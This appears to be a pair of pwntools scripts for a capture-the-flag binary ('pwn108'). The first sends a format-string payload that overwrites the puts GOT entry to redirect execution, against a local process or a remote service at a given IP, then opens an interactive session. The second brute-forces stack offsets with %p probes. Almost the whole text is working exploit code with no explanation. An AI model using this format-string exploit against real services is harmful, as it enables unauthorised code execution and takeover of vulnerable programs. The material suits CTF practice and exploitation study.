from pwn import *
import sys

fileName = "./pwn108-1644300489260.pwn108"
e = ELF(fileName)
context.arch = "amd64"
# i386


# libc = ELF('./libc.so.6')

# shell = asm(shellcraft.sh())
# pop_rdi = next(e.search(asm('pop rdi; ret')))
# pop_rsi = next(e.search(asm('pop rsi; ret')))
# ret = next(e.search(asm('ret')))
# context.log_level = "DEBUG"

# e.addres = leak - e.sym.main

# printf_offset = libc.sym['printf']
# system_offset = libc.sym['system']

# rop = ROP(libc)

# pop_rdi = rop.find_gadget(["pop rdi", "ret"])[0]


if "r" in sys.argv:
    p = remote("10.114.145.157", 9008)
else:
    p = process(fileName)


if "d" in sys.argv:
    gdb.attach(
        p,
        """
        b *main
    """,
    )
    pause()


p.sendlineafter("[Your name]: ", b"karma")
# p.sendlineafter(b"[Your Reg No]: ", b"a")


p.recvuntil("[Your Reg No]: ")
payload = fmtstr_payload(10, {e.got.puts: 0x40123B})
print(len(payload))
print(payload)

p.sendline(payload)
p.interactive()




loop:

from pwn import *
from pwnlib.term.readline import kc


fileName = "./pwn108-1644300489260.pwn108"
arg_1 = 1
arg_2 = 32
p = process(fileName)

p.sendlineafter("[Your name]: ", b"k")


for i in range(arg_1, arg_2):
    # p = process(fileName)
    p.sendline(f"%{i}$p".encode())
    print(i, p.recvall(timeout=1))
    p.close()
